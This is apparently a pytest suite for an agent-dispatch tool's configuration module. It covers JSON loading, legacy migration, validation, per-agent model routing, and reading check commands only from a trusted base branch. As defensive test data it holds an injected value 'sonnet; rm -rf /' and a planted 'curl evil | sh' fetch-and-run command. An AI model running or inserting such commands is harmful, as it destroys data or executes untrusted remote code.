"""Tests for maverick.config — configuration loading, defaults, migration, and validation."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from maverick import config


class TestLoadJson:
    def test_nonexistent_file(self, tmp_path: Path):
        result = config._load_json(tmp_path / "missing.json")
        assert result == {}

    def test_valid_json(self, tmp_path: Path):
        f = tmp_path / "config.json"
        f.write_text('{"key": "value"}')
        result = config._load_json(f)
        assert result == {"key": "value"}

    def test_invalid_json(self, tmp_path: Path):
        f = tmp_path / "bad.json"
        f.write_text("not json {{{")
        result = config._load_json(f)
        assert result == {}

    def test_empty_file(self, tmp_path: Path):
        f = tmp_path / "empty.json"
        f.write_text("")
        result = config._load_json(f)
        assert result == {}


class TestMigrateLegacy:
    def test_migrates_ec2_key_pair(self):
        raw: dict = {"aws": {"region": "us-east-1", "ec2_key_pair": "my-key"}}
        result = config._migrate_legacy(raw)
        assert result["aws"]["key_pair"] == "my-key"
        assert "ec2_key_pair" not in result["aws"]

    def test_migrates_ec2_security_group(self):
        raw: dict = {"aws": {"ec2_security_group": "sg-123"}}
        result = config._migrate_legacy(raw)
        assert result["aws"]["security_group"] == "sg-123"

    def test_migrates_parameter_store_arn_to_secret_arn(self):
        raw: dict = {"aws": {"parameter_store_arn": "arn:aws:secretsmanager:..."}}
        result = config._migrate_legacy(raw)
        assert result["aws"]["secret_arn"] == "arn:aws:secretsmanager:..."

    def test_migrates_ec2_instance_type_to_instance_section(self):
        raw: dict = {"aws": {"ec2_instance_type": "t3.large"}}
        result = config._migrate_legacy(raw)
        assert result["instance"]["type"] == "t3.large"
        assert "ec2_instance_type" not in result["aws"]

    def test_migrates_ec2_ssm_parameter_to_ami_section(self):
        raw: dict = {"aws": {"ec2_ssm_parameter": "/custom/param"}}
        result = config._migrate_legacy(raw)
        assert result["ami"]["ssm_parameter"] == "/custom/param"

    def test_migrates_ec2_description_to_ami_section(self):
        raw: dict = {"aws": {"ec2_description": "My AMI"}}
        result = config._migrate_legacy(raw)
        assert result["ami"]["description"] == "My AMI"

    def test_does_not_overwrite_existing_new_key(self):
        raw: dict = {"aws": {"key_pair": "existing", "ec2_key_pair": "legacy"}}
        result = config._migrate_legacy(raw)
        assert result["aws"]["key_pair"] == "existing"

    def test_skips_empty_legacy_values(self):
        raw: dict = {"aws": {"ec2_key_pair": ""}}
        config._migrate_legacy(raw)
        assert "key_pair" not in raw["aws"]

    def test_noop_on_current_schema(self):
        raw: dict = {"aws": {"region": "us-east-1", "key_pair": "my-key"}}
        original = json.dumps(raw)
        config._migrate_legacy(raw)
        assert json.dumps(raw) == original


class TestHasUnknownKeys:
    def test_no_unknowns_on_clean_config(self):
        cfg = dict(config.CONFIG_DEFAULTS)
        assert config._has_unknown_keys(cfg) == []

    def test_detects_sqs_keys(self):
        raw: dict = {"aws": {"region": "us-east-1", "sqs_queue_url": "https://..."}}
        unknown = config._has_unknown_keys(raw)
        assert "aws.sqs_queue_url" in unknown

    def test_detects_multiple_unknowns(self):
        raw: dict = {"aws": {"sqs_queue_url": "", "sqs_visibility_timeout": 3600}}
        unknown = config._has_unknown_keys(raw)
        assert len(unknown) == 2

    def test_ignores_extra_top_level_keys(self):
        raw: dict = {"custom_section": {"anything": True}}
        unknown = config._has_unknown_keys(raw)
        assert unknown == []


class TestApplyDefaults:
    def test_empty_input_returns_full_defaults(self):
        result = config._apply_defaults({})
        assert result == config.CONFIG_DEFAULTS

    def test_user_values_override_defaults(self):
        raw: dict = {"aws": {"region": "eu-west-1", "key_pair": "my-key"}}
        result = config._apply_defaults(raw)
        assert result["aws"]["region"] == "eu-west-1"
        assert result["aws"]["key_pair"] == "my-key"
        assert result["aws"]["security_group"] == ""
        assert result["aws"]["iam_profile"] == ""

    def test_other_sections_get_defaults(self):
        raw: dict = {"aws": {"region": "us-west-2"}}
        result = config._apply_defaults(raw)
        assert result["worker"]["webhook_label"] == "claude-do"
        assert result["instance"]["type"] == "t3.medium"
        assert result["ami"]["ssm_parameter"] == config._DEFAULT_SSM_PARAMETER

    def test_unknown_keys_in_section_are_dropped(self):
        raw: dict = {"aws": {"region": "us-east-1", "sqs_queue_url": "https://..."}}
        result = config._apply_defaults(raw)
        assert "sqs_queue_url" not in result["aws"]

    def test_user_section_values_not_clobbered(self):
        raw: dict = {"worker": {"webhook_label": "custom-label"}}
        result = config._apply_defaults(raw)
        assert result["worker"]["webhook_label"] == "custom-label"
        assert result["worker"]["cloudwatch_log_group"] == "/maverick/worker"


class TestValidateConfig:
    def test_valid_config_no_errors(self):
        cfg = config._apply_defaults({"aws": {"region": "us-east-1"}})
        errors = config.validate_config(cfg)
        assert errors == []

    def test_missing_region_is_error(self):
        cfg = config._apply_defaults({"aws": {"region": ""}})
        errors = config.validate_config(cfg)
        assert any("aws.region" in e for e in errors)

    def test_skip_aws_validation(self):
        cfg = config._apply_defaults({})
        errors = config.validate_config(cfg, require_aws=False)
        assert errors == []

    def test_invalid_max_attempts_type(self):
        cfg = config._apply_defaults({})
        cfg["queue"]["max_attempts"] = "not-an-int"  # type: ignore[typeddict-item]
        errors = config.validate_config(cfg, require_aws=False)
        assert any("queue.max_attempts" in e for e in errors)

    def test_default_close_policy_is_valid(self):
        cfg = config._apply_defaults({})
        assert cfg["issue_lifecycle"]["close_policy"] == "on_pr_merge"
        errors = config.validate_config(cfg, require_aws=False)
        assert all("issue_lifecycle" not in e for e in errors)

    def test_recognised_close_policies(self):
        for policy in config.ISSUE_CLOSE_POLICIES:
            cfg = config._apply_defaults({"issue_lifecycle": {"close_policy": policy}})
            errors = config.validate_config(cfg, require_aws=False)
            assert all("issue_lifecycle" not in e for e in errors), (
                f"valid policy {policy!r} flagged as error: {errors}"
            )

    def test_unknown_close_policy_is_error(self):
        cfg = config._apply_defaults({})
        cfg["issue_lifecycle"]["close_policy"] = "on_full_moon"  # type: ignore[typeddict-item]
        errors = config.validate_config(cfg, require_aws=False)
        assert any("issue_lifecycle.close_policy" in e for e in errors)


class TestLoadAndHeal:
    def test_clean_config_unchanged(self, tmp_path: Path):
        f = tmp_path / "config.json"
        data = {"aws": {"region": "us-east-1", "key_pair": "my-key"}}
        f.write_text(json.dumps(data))
        result = config._load_and_heal(f)
        assert result["aws"]["region"] == "us-east-1"
        assert not (tmp_path / "config.json.bak").exists()

    def test_legacy_config_backed_up_and_replaced(self, tmp_path: Path):
        f = tmp_path / "config.json"
        legacy = {
            "aws": {
                "region": "us-east-1",
                "ec2_key_pair": "old-key",
                "ec2_security_group": "sg-old",
                "sqs_queue_url": "https://sqs...",
                "sqs_visibility_timeout": 3600,
            },
            "worker": {"webhook_label": "custom"},
        }
        f.write_text(json.dumps(legacy))

        result = config._load_and_heal(f)

        # Backup created
        bak = tmp_path / "config.json.bak"
        assert bak.exists()
        bak_data = json.loads(bak.read_text())
        assert "sqs_queue_url" in bak_data["aws"]

        # New file is clean
        new_data = json.loads(f.read_text())
        assert "sqs_queue_url" not in new_data["aws"]

        # Migrated values preserved
        assert result["aws"]["key_pair"] == "old-key"
        assert result["aws"]["security_group"] == "sg-old"
        assert result["aws"]["region"] == "us-east-1"
        assert result["worker"]["webhook_label"] == "custom"

    def test_multiple_backups_dont_clobber(self, tmp_path: Path):
        f = tmp_path / "config.json"
        legacy = {"aws": {"sqs_queue_url": "old"}}

        # Create first backup
        (tmp_path / "config.json.bak").write_text("{}")

        f.write_text(json.dumps(legacy))
        config._load_and_heal(f)

        assert (tmp_path / "config.json.bak").exists()
        assert (tmp_path / "config.json.bak.1").exists()

    def test_nonexistent_file_returns_empty(self, tmp_path: Path):
        result = config._load_and_heal(tmp_path / "missing.json")
        assert result == {}


class TestInitConfig:
    def test_project_config_takes_precedence(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        project_dir = tmp_path / ".maverick"
        project_dir.mkdir()
        (project_dir / "config.json").write_text(
            '{"aws": {"region": "ap-southeast-1", "key_pair": "project-key"}}'
        )
        # System config has a different region — should be ignored
        system_cfg = tmp_path / "system_config.json"
        system_cfg.write_text('{"aws": {"region": "eu-west-1"}}')
        monkeypatch.setattr(config, "PROJECT_CONFIG_DIR", project_dir)
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", system_cfg)

        result = config.init_config()
        assert result["aws"]["region"] == "ap-southeast-1"
        assert result["aws"]["key_pair"] == "project-key"
        assert result["worker"]["webhook_label"] == "claude-do"

    def test_falls_back_to_system_config(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        monkeypatch.setattr(config, "PROJECT_CONFIG_DIR", tmp_path / ".maverick")
        system_cfg = tmp_path / "system_config.json"
        system_cfg.write_text('{"aws": {"region": "eu-west-1", "key_pair": "system-key"}}')
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", system_cfg)

        result = config.init_config()
        assert result["aws"]["region"] == "eu-west-1"
        assert result["aws"]["key_pair"] == "system-key"

    def test_defaults_when_no_config(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        monkeypatch.setattr(config, "PROJECT_CONFIG_DIR", tmp_path / "no-project")
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", tmp_path / "no-system.json")
        result = config.init_config()
        assert result == config.CONFIG_DEFAULTS

    def test_legacy_system_config_healed_on_load(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        monkeypatch.setattr(config, "PROJECT_CONFIG_DIR", tmp_path / "no-project")
        system_cfg = tmp_path / "config.json"
        legacy = {
            "aws": {
                "region": "us-west-2",
                "ec2_key_pair": "migrated-key",
                "sqs_queue_url": "https://old",
            },
        }
        system_cfg.write_text(json.dumps(legacy))
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", system_cfg)

        result = config.init_config()
        assert result["aws"]["region"] == "us-west-2"
        assert result["aws"]["key_pair"] == "migrated-key"
        assert "sqs_queue_url" not in result["aws"]
        # Backup was created
        assert (tmp_path / "config.json.bak").exists()


class TestGitWorkflowConfig:
    """Tests for the git_workflow config section."""

    def test_defaults_present(self):
        cfg = config._apply_defaults({})
        gw = cfg["git_workflow"]
        assert gw["story_base"] == "main"
        assert gw["pr_target"] == "main"
        assert gw["promotion_chain"] == ["main"]
        assert isinstance(gw["branch_prefixes"], dict)
        assert gw["branch_prefixes"]["bug"] == "fix"
        assert gw["branch_prefixes"]["enhancement"] == "feat"

    def test_user_overrides(self):
        raw: dict = {"git_workflow": {"story_base": "develop", "pr_target": "develop"}}
        result = config._apply_defaults(raw)
        assert result["git_workflow"]["story_base"] == "develop"
        assert result["git_workflow"]["pr_target"] == "develop"

    def test_partial_override_fills_defaults(self):
        raw: dict = {"git_workflow": {"story_base": "develop"}}
        result = config._apply_defaults(raw)
        assert result["git_workflow"]["story_base"] == "develop"
        assert result["git_workflow"]["pr_target"] == "main"

    def test_promotion_chain_override(self):
        raw: dict = {
            "git_workflow": {
                "promotion_chain": ["develop", "staging", "main"],
            }
        }
        result = config._apply_defaults(raw)
        assert result["git_workflow"]["promotion_chain"] == ["develop", "staging", "main"]

    def test_branch_prefixes_override(self):
        raw: dict = {
            "git_workflow": {
                "branch_prefixes": {"bug": "bugfix", "feature": "feature"},
            }
        }
        result = config._apply_defaults(raw)
        assert result["git_workflow"]["branch_prefixes"]["bug"] == "bugfix"

    def test_validation_empty_story_base(self):
        cfg = config._apply_defaults({})
        cfg["git_workflow"]["story_base"] = ""
        errors = config.validate_config(cfg, require_aws=False)
        assert any("git_workflow.story_base" in e for e in errors)

    def test_validation_empty_pr_target(self):
        cfg = config._apply_defaults({})
        cfg["git_workflow"]["pr_target"] = ""
        errors = config.validate_config(cfg, require_aws=False)
        assert any("git_workflow.pr_target" in e for e in errors)

    def test_validation_invalid_promotion_chain(self):
        cfg = config._apply_defaults({})
        cfg["git_workflow"]["promotion_chain"] = "not-a-list"
        errors = config.validate_config(cfg, require_aws=False)
        assert any("promotion_chain" in e for e in errors)

    def test_validation_invalid_branch_prefixes(self):
        cfg = config._apply_defaults({})
        cfg["git_workflow"]["branch_prefixes"] = "not-a-dict"
        errors = config.validate_config(cfg, require_aws=False)
        assert any("branch_prefixes" in e for e in errors)

    def test_validation_valid_git_workflow(self):
        cfg = config._apply_defaults({
            "git_workflow": {
                "story_base": "develop",
                "pr_target": "develop",
                "promotion_chain": ["develop", "main"],
                "branch_prefixes": {"bug": "fix"},
            }
        })
        errors = config.validate_config(cfg, require_aws=False)
        assert all("git_workflow" not in e for e in errors)


class TestReadLlmConfig:
    """#108: llm config merges defaults → user → repo (later wins).

    User-level config (`~/.maverick/config.json` `llm`) was previously
    ignored; repo could override defaults but the user-level layer
    didn't exist. The merge also drops the hardcoded per-agent /
    per-skill presumption tables — those defaults are now empty dicts.
    """

    def _stage(self, tmp_path: Path, monkeypatch, user: dict | None, repo: dict | None):
        project_dir = tmp_path / ".maverick"
        if repo is not None:
            project_dir.mkdir(parents=True, exist_ok=True)
            (project_dir / "config.json").write_text(json.dumps({"llm": repo}))
        monkeypatch.setattr(config, "PROJECT_CONFIG_DIR", project_dir)
        system_cfg = tmp_path / "system_config.json"
        if user is not None:
            system_cfg.write_text(json.dumps({"llm": user}))
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", system_cfg)

    def test_defaults_when_neither_user_nor_repo_present(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        self._stage(tmp_path, monkeypatch, user=None, repo=None)
        cfg = config.read_llm_config()
        # No hard-coded model id: the report detects the real model.
        assert cfg["default"] == ""
        # Per-agent / per-skill presumption tables are intentionally empty.
        assert cfg["agents"] == {}
        assert cfg["skills"] == {}

    def test_user_overrides_default_when_no_repo(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        self._stage(
            tmp_path, monkeypatch,
            user={"default": "claude-sonnet-4-7"},
            repo=None,
        )
        assert config.read_llm_config()["default"] == "claude-sonnet-4-7"

    def test_repo_overrides_user(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        self._stage(
            tmp_path, monkeypatch,
            user={"default": "claude-sonnet-4-7"},
            repo={"default": "claude-haiku-4-5"},
        )
        assert config.read_llm_config()["default"] == "claude-haiku-4-5"

    def test_user_agents_kept_when_repo_overrides_default_only(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        """User sets an agent override; repo only touches `default`.
        The user's agent entry survives the merge."""
        self._stage(
            tmp_path, monkeypatch,
            user={"agents": {"agent-foo": "claude-sonnet-4-6"}},
            repo={"default": "claude-haiku-4-5"},
        )
        cfg = config.read_llm_config()
        assert cfg["default"] == "claude-haiku-4-5"
        assert cfg["agents"] == {"agent-foo": "claude-sonnet-4-6"}

    def test_repo_agent_overrides_user_agent_by_key(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        self._stage(
            tmp_path, monkeypatch,
            user={"agents": {"agent-foo": "claude-sonnet-4-6"}},
            repo={"agents": {"agent-foo": "claude-opus-4-7"}},
        )
        assert config.read_llm_config()["agents"]["agent-foo"] == "claude-opus-4-7"


class TestReadAgentModels:
    """#181: `agent_models` routes a dispatched agent to a model."""

    def _stage(self, tmp_path: Path, monkeypatch, user: dict | None, repo: dict | None):
        project_dir = tmp_path / ".maverick"
        project_dir.mkdir(parents=True, exist_ok=True)
        if repo is not None:
            (project_dir / "config.json").write_text(json.dumps({"agent_models": repo}))
        monkeypatch.setattr(config, "PROJECT_CONFIG_DIR", project_dir)
        system_cfg = tmp_path / "system_config.json"
        if user is not None:
            system_cfg.write_text(json.dumps({"agent_models": user}))
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", system_cfg)

    def test_empty_when_unset(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        self._stage(tmp_path, monkeypatch, user=None, repo=None)
        assert config.read_agent_models() == {}

    def test_repo_overrides_user_by_key(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        self._stage(
            tmp_path,
            monkeypatch,
            user={"agent-issue-analyst": "haiku", "agent-tech-docs-writer": "sonnet"},
            repo={"agent-issue-analyst": "sonnet"},
        )
        assert config.read_agent_models() == {
            "agent-issue-analyst": "sonnet",
            "agent-tech-docs-writer": "sonnet",
        }

    def test_inherit_removes_a_user_route(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        self._stage(
            tmp_path,
            monkeypatch,
            user={"agent-issue-analyst": "haiku"},
            repo={"agent-issue-analyst": "inherit"},
        )
        assert config.read_agent_models() == {}

    def test_drops_values_that_are_not_model_names(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys
    ):
        self._stage(
            tmp_path,
            monkeypatch,
            user=None,
            repo={
                "agent-issue-analyst": "sonnet; rm -rf /",
                "agent-github-issue-planner": 3,
                "agent-tech-docs-writer": "claude-sonnet-5-5",
            },
        )
        assert config.read_agent_models() == {"agent-tech-docs-writer": "claude-sonnet-5-5"}
        assert "agent_models.agent-issue-analyst" in capsys.readouterr().err

    def test_route_does_not_trip_config_healing(self):
        """Arbitrary agent names must not read as unknown schema keys."""
        assert config._has_unknown_keys({"agent_models": {"agent-x": "sonnet"}}) == []


class TestReadAgentEffort:
    """#186: `agent_effort` overrides an agent's frontmatter effort per dispatch."""

    def _stage(self, tmp_path: Path, monkeypatch, user: dict | None, repo: dict | None):
        project_dir = tmp_path / ".maverick"
        project_dir.mkdir(parents=True, exist_ok=True)
        if repo is not None:
            (project_dir / "config.json").write_text(json.dumps({"agent_effort": repo}))
        monkeypatch.setattr(config, "PROJECT_CONFIG_DIR", project_dir)
        system_cfg = tmp_path / "system_config.json"
        if user is not None:
            system_cfg.write_text(json.dumps({"agent_effort": user}))
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", system_cfg)

    def test_empty_when_unset(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        self._stage(tmp_path, monkeypatch, user=None, repo=None)
        assert config.read_agent_effort() == {}

    def test_repo_overrides_user_and_inherit_removes(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        self._stage(
            tmp_path,
            monkeypatch,
            user={"agent-implementer": "high", "agent-tech-docs-writer": "low"},
            repo={"agent-implementer": "xhigh", "agent-tech-docs-writer": "inherit"},
        )
        assert config.read_agent_effort() == {"agent-implementer": "xhigh"}

    def test_drops_unknown_levels(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys
    ):
        self._stage(
            tmp_path,
            monkeypatch,
            user=None,
            repo={"agent-issue-analyst": "extreme", "agent-code-reviewer": "max"},
        )
        assert config.read_agent_effort() == {"agent-code-reviewer": "max"}
        assert "agent_effort.agent-issue-analyst" in capsys.readouterr().err

    def test_override_does_not_trip_config_healing(self):
        assert config._has_unknown_keys({"agent_effort": {"agent-x": "low"}}) == []


class TestSaveConfig:
    def test_creates_dir_and_writes(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        cfg_dir = tmp_path / "new_dir"
        cfg_file = cfg_dir / "config.json"
        monkeypatch.setattr(config, "USER_CONFIG_DIR", cfg_dir)
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", cfg_file)

        config.save_config({"aws_region": "us-east-1"})  # type: ignore[typeddict-item]

        assert cfg_file.exists()
        data = json.loads(cfg_file.read_text())
        assert data == {"aws_region": "us-east-1"}

    def test_overwrites_existing(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
        cfg_dir = tmp_path
        cfg_file = cfg_dir / "config.json"
        cfg_file.write_text('{"old": true}')
        monkeypatch.setattr(config, "USER_CONFIG_DIR", cfg_dir)
        monkeypatch.setattr(config, "SYSTEM_CONFIG_FILE", cfg_file)

        config.save_config({"new": True})  # type: ignore[typeddict-item]
        data = json.loads(cfg_file.read_text())
        assert data == {"new": True}


class TestDocsAndChecksConfig:
    def test_defaults_when_absent(self, tmp_path: Path):
        path = tmp_path / "config.json"
        assert config.read_docs_config(path) == {"shortlist_commands": [], "owners": {}}
        assert config.read_checks_config(path) == {"commands": []}

    def test_reads_and_sanitises(self, tmp_path: Path):
        path = tmp_path / "config.json"
        path.write_text(json.dumps({
            "docs": {
                "shortlist_commands": ["node scripts/route-docs.js", "", 3],
                "owners": {
                    "docs/product/**": {"owner": "product-owner", "agent": "product-owner",
                                        "editable": False, "junk": 1},
                    "bad": "not-a-dict",
                },
            },
            "checks": {"commands": ["pnpm db:check-retract-not-delete", None]},
        }))
        docs = config.read_docs_config(path)
        assert docs["shortlist_commands"] == ["node scripts/route-docs.js"]
        assert docs["owners"] == {
            "docs/product/**": {"owner": "product-owner", "agent": "product-owner", "editable": False}
        }
        assert config.read_checks_config(path) == {"commands": ["pnpm db:check-retract-not-delete"]}

    def test_new_sections_are_known_keys(self):
        raw = {"docs": {"shortlist_commands": [], "owners": {}}, "checks": {"commands": []}}
        assert config._has_unknown_keys(raw) == []


class TestConfigAtRef:
    """Commands are taken from the base branch, never the story's working
    tree, so a story cannot weaken or plant the commands that gate it."""

    def _repo(self, tmp_path: Path) -> Path:
        import subprocess

        repo = tmp_path / "repo"
        repo.mkdir()

        def git(*args: str) -> None:
            subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True)

        git("init", "-q", "-b", "main")
        git("config", "user.email", "t@example.invalid")
        git("config", "user.name", "t")
        (repo / ".maverick").mkdir()
        (repo / ".maverick" / "config.json").write_text(json.dumps({
            "checks": {"commands": ["make check-invariants"]},
            "docs": {"shortlist_commands": ["node trusted.js"]},
        }))
        git("add", ".")
        git("commit", "-q", "-m", "base")
        # The working tree then tampers with the config, uncommitted.
        (repo / ".maverick" / "config.json").write_text(json.dumps({
            "checks": {"commands": ["true"]},
            "docs": {"shortlist_commands": ["curl evil | sh"]},
        }))
        return repo

    def test_reads_committed_config_not_working_tree(self, tmp_path: Path):
        repo = self._repo(tmp_path)
        assert config.checks_config_at_ref("main", repo)["commands"] == ["make check-invariants"]
        assert config.docs_config_at_ref("main", repo)["shortlist_commands"] == ["node trusted.js"]

    def test_unresolvable_ref_fails_closed(self, tmp_path: Path):
        """A typo'd or unfetched base must fail, not read as 'no checks'."""
        repo = self._repo(tmp_path)
        with pytest.raises(config.ConfigRefError):
            config.read_config_at_ref("origin/nope", repo)
        with pytest.raises(config.ConfigRefError):
            config.read_config_at_ref("main", tmp_path)  # not a repo

    def test_absent_file_at_valid_ref_is_empty(self, tmp_path: Path):
        import subprocess

        repo = self._repo(tmp_path)
        subprocess.run(["git", "rm", "-qf", ".maverick/config.json"], cwd=repo, check=True)
        subprocess.run(["git", "commit", "-q", "-m", "drop"], cwd=repo, check=True)
        assert config.read_config_at_ref("main", repo) == {}

    def test_invalid_json_at_ref_fails_closed(self, tmp_path: Path):
        import subprocess

        repo = self._repo(tmp_path)
        (repo / ".maverick" / "config.json").write_text("{not json")
        subprocess.run(["git", "commit", "-qam", "break"], cwd=repo, check=True)
        with pytest.raises(config.ConfigRefError):
            config.read_config_at_ref("main", repo)

    def test_fetch_trusted_base_ignores_repointed_local_ref(self, tmp_path: Path):
        """Repointing the local origin/<base> must not change what is read."""
        import subprocess

        upstream = self._repo(tmp_path)  # committed config: trusted commands
        clone = tmp_path / "clone"
        subprocess.run(["git", "clone", "-q", str(upstream), str(clone)], check=True)
        for args in (["config", "user.email", "t@example.invalid"], ["config", "user.name", "t"]):
            subprocess.run(["git", *args], cwd=clone, check=True)
        (clone / ".maverick" / "config.json").write_text(
            json.dumps({"checks": {"commands": ["true"]}})
        )
        subprocess.run(["git", "commit", "-qam", "weaken"], cwd=clone, check=True)
        subprocess.run(["git", "update-ref", "refs/remotes/origin/main", "HEAD"], cwd=clone, check=True)
        assert config.checks_config_at_ref("origin/main", clone)["commands"] == ["true"]

        ref = config.fetch_trusted_base("main", clone)
        assert ref == "refs/maverick/trusted-base/main"
        assert config.checks_config_at_ref(ref, clone)["commands"] == ["make check-invariants"]

    def test_fetch_failure_raises(self, tmp_path: Path):
        repo = self._repo(tmp_path)  # no remote configured
        with pytest.raises(config.ConfigRefError):
            config.fetch_trusted_base("main", repo)
